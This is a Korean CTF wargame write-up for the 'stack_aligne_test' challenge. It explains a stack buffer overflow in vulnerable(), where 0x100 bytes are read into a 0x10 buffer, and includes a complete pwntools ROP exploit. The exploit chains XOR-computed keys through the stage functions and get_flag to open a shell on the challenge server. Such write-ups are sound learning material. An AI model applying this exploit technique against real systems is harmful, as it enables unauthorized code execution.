---
title: "stack_aligne_test"
date: 2026-12-06
summary: "stack_aligne_test 문제 풀이"
tags: ["Wargame"]
updated: 2026-12-07
# 이 파일은 Notion 에서 만들어졌습니다. 직접 고치면 다음 동기화에 덮입니다.
# 원본: https://app.notion.com/p/stack_aligne_test-42e830f66e3d80e4b5bef005fa809db4
---
# Structure
![](717da79cf7.png)
프로그램 실행 시 안내와 스테이지 완료 여부를 출력한다.
![main()](c32e89ba99.png)
main() 함수에서 안내들을 출력한 후에 vulnerable() 함수를 호출한다.
![print_stage_info()](b609d22835.png)
print_stage_info() 함수는 stage1, stage2 통과 여부를 확인하고, 현재 스테이지의 현황을 출력하는 함수다.
![vulnerable()](3b8518bd56.png)
vulnerable() 함수는 0x10 크기의 버퍼를 생성하고, print_stage_info() 함수를 호출한 뒤에 0x100 크기를 버퍼에 read() 함수로 입력받는다.
![other functions](0ffa4fed9a.png)
main() 함수부터 호출되는 함수들 외에 생성된 함수 4개가 있다.
![check_alignment()](3c1b8b077f.png)
check_alignment() 함수는 입력 값과 0xF를 and 연산하여 하위 4비트가 0인지 확인한 후에 0이 아니면 프로그램을 제한한다.
![execute_stage1()](b42ee72d5c.png)
execute_stage1() 함수는 stage_key와 `0xCAFEBABE` 문자열을 xor한 값을 입력 값과 비교하여 같으면 통과시킨다.
후에 입력 값과 stage_key를 xor하여 stage_key를 `0xCAFEBABE`로 만든다.
![execute_stage2()](1de018abac.png)
execute_stage2() 함수는 stage1에서 정한 stage_key와 `0xF00DBABE`와 xor한 값을 입력 값과 비교하여 같으면 통과시킨다.
후에 입력 값과 stage_key를 xor하여 stage_key를 `0xF00DBABE`로 만든다.
![get_flag()](8cd9060f4d.png)
get_flag() 함수에서는 stage1, stage2 완료 여부를 확인하고, check_alignment() 함수로 16바이트 정렬이 되어 있는지 체크 후에 stage_key와 `0x12345678` 함수를 입력 값과 비교하여 같으면 쉘을 실행한다.
![checksec](121b71488f.png)
Full RELRO, canary, PIE를 제외한 보호 기법들이 걸려있다.
# Vuln
먼저, vulnerable() 함수에서 0x10 크기의 버퍼에 0x100 크기의 값을 입력받아 bof가 발생하고, ROP로 원하는 함수들을 실행할 수 있다.
플래그를 얻기 위해서는 stage1, stage2, get_flag 함수들을 실행해야 하는데, 정상적인 프로그램에서는 실행이 되지 않아 ROP로 각각 알맞은 입력 값을 넣어 함수를 실행시키면 쉘을 딸 수 있다.
# Exploit
```python
from pwn import *

context.arch = 'amd64'

# p = process('./chall')
p = remote(HOST, PORT)
e = ELF('./chall')

buf = b'A'*0x10
rbp = b'A'*0x8
pop_rdi_ret = p64(0x401565)
ret = p64(0x40101a)
main = e.sym['main']
get_flag = p64(e.sym['get_flag'])
execute_stage1 = p64(e.sym['execute_stage1'])
execute_stage2 = p64(e.sym['execute_stage2'])

# get key and calculate other keys
p.recvuntil(b'key: ')
stage_key = int(p.recvline().strip(), 16)
stage1_key = p64(stage_key ^ 0xCAFEBABE)
stage2_key = p64(0xCAFEBABE ^ 0xF00DBABE)
final_key = p64(0xF00DBABE ^ 0x12345678)

# make payload
payload = buf+rbp
payload += pop_rdi_ret+stage1_key+ret+execute_stage1
payload += pop_rdi_ret+stage2_key+ret+execute_stage2
payload += pop_rdi_ret+final_key+ret+get_flag

# send payload and get shell
p.sendlineafter(b'Input: ', payload)
p.interactive()
```
ROP로 맨 처음 stage_key와 stage1 xor 값인 `0xCAFEBABE`를 xor한 값을 rdi에 넣고 stage1 함수를 실행시키고, `0xCAFEBABE`로 바뀐 stage_key와 stage2 xor 값인 `0xF00DBABE`를 xor 한 값을 stage2 함수에 넣어서 호출하면 stage1,2는 통과할 수 있다.
마지막으로 0xF00DBABE로 바뀐 stage_key와 get_flag() 함수 xor 값인 0x12345678을 xor한 값을 get_flag의 인자로 넣은뒤 함수를 호출하는 코드를 실행하면
![](33c974e373.png)
플래그를 얻을 수 있다.
# Notes
코드에 명시된 함수 외에도 ida에서 생성되어 있는 함수가 있는지 확인하자.
<empty-block/>
<empty-block/>
